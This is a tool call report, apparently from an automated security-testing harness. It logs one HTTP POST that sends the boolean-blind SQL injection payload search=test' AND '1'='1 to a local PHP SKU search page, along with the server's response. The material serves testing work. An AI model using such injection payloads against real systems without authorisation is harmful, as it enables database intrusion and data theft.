# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: test_sqli_boolean_blind_true
- **Call ID**: 3EyM6DpuL5rHb5uAxf1XVPj5WsV

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: search=test' AND '1'='1
content-type: application/x-www-form-urlencoded
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (276 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 23

search=test' AND '1'='1
[info] remote 127.0.0.1:8081 is open
[info] dns: 154ns, connect: 170.641µs, server: 14.631979ms, total: 15.313042ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:276] saved to /home/djx/yakit-projects/temp/http-request-3489937755.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-1702696982.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 02:49:38 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
